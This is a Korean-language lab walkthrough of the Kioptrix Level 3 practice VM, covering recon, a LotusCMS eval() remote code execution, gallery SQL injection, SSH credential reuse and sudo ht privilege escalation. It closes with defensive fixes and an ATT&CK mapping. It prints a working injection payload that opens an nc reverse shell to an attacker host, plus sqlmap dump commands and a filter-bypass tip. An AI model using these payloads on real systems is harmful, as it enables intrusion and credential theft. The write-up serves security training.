# Kioptrix Level 3

**두 개의 독립 초기 침투 벡터**(LotusCMS `eval()` RCE / Gallery SQLi)가 모두 같은 자격증명 노출로 수렴하는 머신이다. `dev_accounts` 테이블의 자격증명으로 `loneferret` 계정에 SSH로 전환(credential reuse)하고, `sudo ht` 오설정으로 `/etc/passwd`를 편집해 root를 얻었다.

> 로컬 랩. 대상 `192.168.x.137`(`kioptrix3.com`), 공격자 VM `192.168.x.132`. 웹앱이 호스트네임 기반 링크를 써서 공격자 `/etc/hosts`에 `kioptrix3.com`을 추가했다.

대상: Apache 2.2.8 / PHP 5.2.4 / **LotusCMS** / MySQL.

---

## 1. 정찰

```bash
nmap -sn 192.168.x.0/24
nmap -sV -sC kioptrix3.com
gobuster dir -u http://kioptrix3.com -w <wordlist>
```

![nmap 호스트 디스커버리](images/kioptrix-level-3/01_host-discovery.png)
![nmap 서비스 스캔](images/kioptrix-level-3/02_nmap-service-scan.png)
![gobuster 실행](images/kioptrix-level-3/04_gobuster-run.png)
![gobuster 결과](images/kioptrix-level-3/05_gobuster-results.png)

gobuster로 `/gallery/`, `/phpmyadmin/` 등을 찾았고, 메인 페이지에서 **LotusCMS**를 식별했다.

![LotusCMS 로그인](images/kioptrix-level-3/03_lotuscms-login.png)

## 2. 초기 침투 (A) — LotusCMS `eval()` RCE

LotusCMS는 `page` 파라미터를 `eval()`에 넘기는 인증 없는 RCE(CVE-2011-0518)가 있다. Metasploit 모듈(`lcms_php_exec`)은 세션 생성에 실패했고, Exploit-DB 항목은 실행 스크립트가 아닌 **텍스트 어드바이저리**라 수동으로 재현했다.

```bash
nc -lvnp 4444
curl -G "http://kioptrix3.com/index.php" \
  --data-urlencode "page=index');system('nc -e /bin/bash 192.168.x.132 4444');#"
```

![searchsploit LotusCMS](images/kioptrix-level-3/09_searchsploit-lotuscms.png)
![RCE 페이로드](images/kioptrix-level-3/10_rce-payload.png)
![www-data 리버스 쉘](images/kioptrix-level-3/11_reverseshell-wwwdata.png)

`www-data(uid 33)` 쉘을 얻고 python으로 TTY를 안정화했다.

![TTY 업그레이드](images/kioptrix-level-3/12_tty-upgrade.png)

**트러블슈팅 — 조용한 실패:** `page` 파라미터에 `&`·`>&`·`|` 같은 메타문자를 넣으면 에러 없이 기본 index로 폴백됐다(입력 필터 정황). 공백·`;`는 통과했고, 위험 문자를 안 쓰는 `nc -e /bin/bash` 페이로드로 우회했다. **payload가 에러 없이 조용히 실패하면 입력 필터를 의심하고 문자 단위로 통과 여부를 테스트한다**는 교훈.

## 3. 초기 침투 (B) — Gallery SQL 인젝션

`gallery.php`는 눈에 띄는 `sort` 파라미터가 아니라 **`id`(WHERE 절)**가 취약했다. "모든 파라미터를 테스트"의 사례다.

```bash
sqlmap -u "http://kioptrix3.com/gallery/gallery.php?id=2&sort=views" \
  -p id --batch -D gallery -T dev_accounts --dump
```

![gallery sort 파라미터](images/kioptrix-level-3/06_gallery-sort.png)
![gallery id 파라미터](images/kioptrix-level-3/07_gallery-id-sort.png)
![SQLi 에러](images/kioptrix-level-3/08_sqli-error.png)
![sqlmap dev_accounts](images/kioptrix-level-3/13_sqlmap-devaccounts.png)
![sqlmap databases](images/kioptrix-level-3/14_sqlmap-databases.png)
![sqlmap tables](images/kioptrix-level-3/15_sqlmap-tables.png)
![sqlmap dump](images/kioptrix-level-3/16_sqlmap-dump.png)

`dev_accounts` 테이블에는 **솔트 없는 MD5** 해시가 저장돼 있어 sqlmap이 즉시 크랙했다.

| 계정 | 비밀번호 | 비고 |
|---|---|---|
| dreg | (크랙됨) | `/bin/rbash` 제한 셸 |
| loneferret | (크랙됨) | `/bin/bash`, `sudo ht` 가능 → root 경로 |

> 수동으로 UNION 구조를 이해한 뒤 sqlmap으로 덤프를 가속하는 흐름. 실무에선 RoE·운영 DB 보호 때문에 `--risk`/`--level`을 조절하거나 자동화 툴을 못 쓰기도 해서, 수동 기본기가 필요하다.

## 4. Lateral Movement — credential reuse

DB 계정명이 `/etc/passwd`의 사람 계정과 일치한다는 점에서 **DB 비번 = OS 비번** 재사용을 가설로 세우고 SSH 로그인으로 검증했다(되돌릴 수 있는 싼 테스트). 구형 서버라 레거시 알고리즘을 명시적으로 켜야 했다.

```bash
ssh -oHostKeyAlgorithms=+ssh-rsa -oKexAlgorithms=+diffie-hellman-group1-sha1 loneferret@kioptrix3.com
```

![SSH loneferret](images/kioptrix-level-3/17_ssh-loneferret.png)

## 5. 권한 상승 — `sudo ht` 오설정

`sudo -l` 결과 `loneferret`이 `ht`(에디터)를 NOPASSWD로 실행할 수 있었다. `ht`는 root 권한으로 뜨므로 `/etc/passwd`를 직접 편집해 `loneferret`의 UID를 `1000 → 0`으로 바꾼다.

```bash
export TERM=xterm
sudo ht /etc/passwd      # UID 1000 → 0, 저장
# → SSH 재로그인 → id → uid=0(root)
```

![ht로 passwd 편집](images/kioptrix-level-3/18_ht-edit-passwd.png)
![UID 0 반영](images/kioptrix-level-3/19_passwd-uid0.png)
![root flag](images/kioptrix-level-3/20_root-flag.png)

UID 0은 root 권한이지만 **이미 인증된 세션은 그대로**라, SSH 재로그인 시점에 새 UID가 부여돼 root가 된다. (`/etc/passwd`는 root 소유 read-only라 `vi`로는 저장되지 않고, root로 실행되는 `sudo ht`만이 쓰기 가능했다.)

---

## 발견 취약점 요약

| # | 취약점 | 위치 | 심각도 |
|---|---|---|---|
| 1 | LotusCMS `eval()` 인증 없는 RCE | `page` 파라미터 (CVE-2011-0518) | Critical |
| 2 | SQL Injection | `gallery.php?id=` (WHERE 절) | Critical |
| 3 | 취약한 자격증명 저장 | `dev_accounts` (솔트 없는 MD5) | High |
| 4 | 자격증명 재사용 (DB=OS 비번) | loneferret/dreg | High |
| 5 | sudo 오설정 (`ht` NOPASSWD) | `/etc/sudoers` | High → root |

두 독립 침투 벡터(RCE/SQLi)가 모두 "같은 자격증명 노출"로 수렴한다는 점이 이 머신의 핵심이고, 보고서에는 둘을 각각 독립 취약점으로 기록한 뒤 체인으로 연결한다.

## 방어 관점

- LotusCMS 최신화, `page` 파라미터 입력 검증·`eval()` 제거
- 갤러리 쿼리 **파라미터 바인딩**
- 비밀번호 **솔트 + 강한 해시**, DB·OS 비번 분리(재사용 금지)
- `sudo` 규칙에서 임의 파일 편집이 가능한 `ht` 제거(최소 권한)

## MITRE ATT&CK 매핑

> **원칙:** ATT&CK은 취약점 종류(CWE)가 아니라 **피해자 환경에서 관측 가능한 공격자 행위**를 분류한다. "타깃 로그에 흔적이 남나?"가 매핑 여부의 기준.

### 매핑 지도

ATT&CK Navigator 레이어로 만들어 공격 체인 순서(Recon → Privilege Escalation)를 점수로 표시했다(레이어 JSON: [kioptrix-level-3-attack-layer.json](kioptrix-level-3-attack-layer.json)).

![ATT&CK Navigator 매핑 캡처](images/kioptrix-level-3/01_attck-navigator.png)

### 매핑 표

| 수행 내용 | Tactic | Technique | ID | 비고 |
|---|---|---|---|---|
| `nmap -sn` 호스트 디스커버리 | Reconnaissance | Active Scanning: Scanning IP Blocks | T1595.001 | Kali에서 수행 |
| `nmap -sV -sC` 서비스·버전 스캔 | Reconnaissance | Active Scanning: Vulnerability Scanning | T1595.002 | SSH/Apache 버전, LotusCMS 식별 |
| `gobuster dir` 워드리스트 스캔 | Reconnaissance | Active Scanning: Wordlist Scanning | T1595.003 | `/gallery/`, `/phpmyadmin/` 발견. 2026-10 개정으로 신설된 ID |
| LotusCMS `page` 파라미터 `eval()` RCE | Initial Access | Exploit Public-Facing Application | T1190 | CVE-2011-0518 — 벡터 A |
| Gallery `id` 파라미터 SQL Injection (sqlmap) | Initial Access | Exploit Public-Facing Application | T1190 | 벡터 B. 같은 Technique, 다른 취약점(CWE-89) |
| `nc -e` 리버스쉘 (+ `pty.spawn` TTY 안정화) | Execution | Command and Scripting Interpreter: Unix Shell | T1059.004 | www-data(uid=33) 획득 |
| `dev_accounts` 테이블 덤프 | Credential Access | Unsecured Credentials | T1552 | 앱 DB에 솔트 없는 MD5로 저장된 자격증명 |
| 솔트 없는 MD5 해시 크랙 | Credential Access | Brute Force: Password Cracking | T1110.002 | 솔트 없어 즉시 크랙됨 |
| `ssh`로 사람 계정 전환 (credential reuse) | Lateral Movement | Remote Services: SSH | T1021.004 | www-data 발판 → 사람 계정 |
| `find -perm -4000`, `sudo -l` 로컬 열거 | Discovery | Permission Groups Discovery: Local Groups | T1069.001 | 비표준 SUID(`ht`)·NOPASSWD sudo 식별 |
| `sudo ht`로 `/etc/passwd` 편집 → root | Privilege Escalation | Abuse Elevation Control Mechanism: Sudo | T1548.003 | 공식 매핑상 Privilege Escalation·Defense Evasion 두 Tactic에 걸침 |

**매핑 제외 (타깃에 흔적 없음):** `searchsploit` 검색·PoC 열람, Metasploit 모듈 선택/시도, `pty.spawn`(이미 얻은 쉘의 사용성 작업), 인젝션 불가로 끝난 네거티브 테스트(phpMyAdmin·관리자 로그인 `'` 테스트) → 매핑 대상 아님.

**Recon vs Discovery:** `nmap`·`gobuster`는 침투 전·Kali에서 → Reconnaissance. `find`·`sudo -l`은 셸 확보 후 타깃 내부에서 → Discovery. 기준은 네트워크가 아니라 **발판 유무**.

## 사용 도구

`nmap` · `gobuster` · `curl` · `nc` · `sqlmap` · `ssh` · `ht` · LotusCMS RCE(CVE-2011-0518)

## 개념 정리

이 머신을 풀며 정리한 방법론 Q&A(2벡터 비교, credential reuse 검증, sudo 권한 남용 등)는 [kioptrix-level-3-concepts.md](kioptrix-level-3-concepts.md) 참고.
